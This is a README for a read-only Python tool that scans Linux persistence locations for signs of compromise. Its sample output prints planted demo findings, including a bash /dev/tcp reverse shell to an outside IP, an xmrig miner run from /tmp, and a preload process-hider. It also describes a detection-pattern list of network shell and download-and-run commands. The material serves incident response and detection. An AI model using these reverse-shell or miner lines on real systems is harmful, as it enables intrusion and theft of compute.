# persistcheck

```
                     _     _       _               _
 _ __   ___ _ __ ___(_)___| |_ ___| |__   ___  ___| | __
| '_ \ / _ \ '__/ __| / __| __/ __| '_ \ / _ \/ __| |/ /
| |_) |  __/ |  \__ \ \__ \ || (__| | | |  __/ (__|   <
| .__/ \___|_|  |___/_|___/\__\___|_| |_|\___|\___|_|\_\
|_|
```

Checks all the places Linux malware likes to hide so it comes back after a reboot. Cron, systemd, bashrc and the other startup files, rc.local, `/etc/ld.so.preload`, user accounts, SSH keys and sudoers. If it sees a reverse shell, a miner, `curl | bash`, something running from `/tmp` or an extra root account, it flags it and tells you why.

It only reads files. It doesn't delete, kill or change anything, that part's up to you.

Getting into a box is only half of it, the attacker also wants to stay in. On Linux there aren't that many ways to do that, and pretty much every CTF box I've rooted and every Linux malware writeup I've read uses the same few spots. So I listed them and made something that checks all of them at once. It's the first thing I'd want to know on a machine I don't trust.

Plain Python, nothing to install.

## What it checks

| Check | Where | Flags |
|---|---|---|
| `cron` | `/etc/crontab`, `/etc/cron.d`, cron.hourly up to cron.monthly, every user crontab | suspicious commands |
| `systemd` | `/etc/systemd/system` and every user's `~/.config/systemd/user` | suspicious `Exec` lines |
| `shell-init` | `/etc/profile`, `profile.d`, `bash.bashrc`, every user's `.bashrc`, `.profile`, `.zshrc` etc | suspicious lines, history turned off, `sudo` aliased to something else |
| `rc.local` | `/etc/rc.local` | suspicious commands |
| `ld.so.preload` | `/etc/ld.so.preload` | anything at all, it's empty on normal systems |
| `accounts` | `/etc/passwd` | extra UID 0 accounts, empty passwords |
| `ssh-keys` | every `authorized_keys` and `authorized_keys2` | forced commands, the old `keys2` file, keys that log in as root |
| `sudoers` | `/etc/sudoers`, `/etc/sudoers.d` | `NOPASSWD: ALL` for anyone who isn't root |

"Suspicious command" means anything in `patterns.py`. That's stuff like `curl | bash`, `base64 -d | sh`, `/dev/tcp/` reverse shells, `nc -e`, `bash -i`, Python or Perl one liners that open a socket, anything running from `/tmp`, `/dev/shm` or `/var/tmp`, miners like xmrig, `LD_PRELOAD=`, `mkfifo`, and turning off shell history. There are a couple of softer ones too like `PROMPT_COMMAND` and `nohup`.

## Usage

```bash
# check this machine (sudo so it can read sudoers and root's stuff)
sudo python3 -m persistcheck.cli

# check a disk image or copied filesystem without booting it
python3 -m persistcheck.cli --root /mnt/evidence

# only some checks, and list everything instead of just the sus stuff
python3 -m persistcheck.cli --only cron,systemd,ssh-keys --all

# export
python3 -m persistcheck.cli --json audit.json --csv audit.csv
```

It exits with 1 if anything medium or worse shows up, so you can run it nightly and only hear about it when something's off.

## Trying it out

`make_demo_root.py` creates a fake Linux filesystem in a folder with 11 different kinds of persistence planted in it, plus some normal files that shouldn't get flagged. Nothing gets installed or run, they're just text files.

```bash
python3 make_demo_root.py
python3 -m persistcheck.cli --root demo_root
```

## Sample output

```
[HIGH  ] cron  /var/spool/cron/crontabs/tojii:1
      @reboot bash -i >& /dev/tcp/203.0.113.66/4444 0>&1
      reverse shell via /dev/tcp, interactive shell. Bash's /dev/tcp trick is the classic one line reverse shell.

[HIGH  ] systemd  /etc/systemd/system/dbus-helper.service:5
      ExecStart=/tmp/.cache/xmrig -o stratum+tcp://203.0.113.66:3333
      runs from a temp folder, crypto miner. Anyone can write to /tmp and /dev/shm. Real services don't live there, malware loves it.

[HIGH  ] ld.so.preload  /etc/ld.so.preload:1
      /usr/lib/libprocesshider.so
      A library is forced into every process on the system. Normal machines leave this empty.

[MEDIUM] ssh-keys  /root/.ssh/authorized_keys:1
      command="/tmp/.k" ssh-ed25519 ...oKey0002 backup@nowhere
      Key with a forced command. Can be legit (backups, git) or a hidden backdoor. Check what it runs.

------------------------------------------------------------
Summary
  root          : demo_root
  files read    : 16
  high          : 8
  medium        : 4
  low           : 0
  info          : 0
------------------------------------------------------------
```

A few things I made sure of. When you point it at a copied disk with `--root`, it won't follow a symlink that leads outside that folder, otherwise a link like `etc/cron.d/x -> /etc/shadow` would end up reading your own machine instead of the evidence. Files on a hacked box are attacker controlled, so control characters get replaced with `?` before printing. And it never prints a whole SSH key, just the type, the last 8 characters and the comment so you can tell them apart. All of that has tests.

## Files

```
persistcheck/
├── persistcheck/
│   ├── patterns.py   # what counts as suspicious and why
│   ├── checks.py     # one function per hiding spot
│   ├── reporter.py   # terminal output
│   ├── exporter.py   # JSON and CSV
│   └── cli.py
├── make_demo_root.py # builds the fake infected filesystem
└── tests/test_checks.py
```

## Tests

```bash
python3 tests/test_checks.py
```

14 tests. The demo filesystem has every kind of persistence it looks for plus clean files that must not get flagged, and the tests check both. I also ran it on a clean Linux box to make sure it stays quiet when nothing's wrong.

## Limits

Linux only. Windows has its own spots (Run keys, scheduled tasks, services, WMI) and that would need its own tool. It reads config files, it doesn't look at running processes or kernel modules, and a good kernel rootkit can hide from anything running on the same machine. That's why running it with `--root` on an offline copy is the better way. It skips the vendor systemd units in `/usr/lib/systemd` on purpose because there are hundreds of them. And a match doesn't automatically mean malware, some real installers do pipe curl into bash, so read the reason and decide.

Built with AI help, but I went through it, understand how it works and tested it myself.

## Stuff I might add

Flagging files that changed in the last few days, checking `/etc/init.d`, `/etc/xdg/autostart` and udev rules, looking for weird SUID binaries, and maybe a Windows version.

## License

MIT
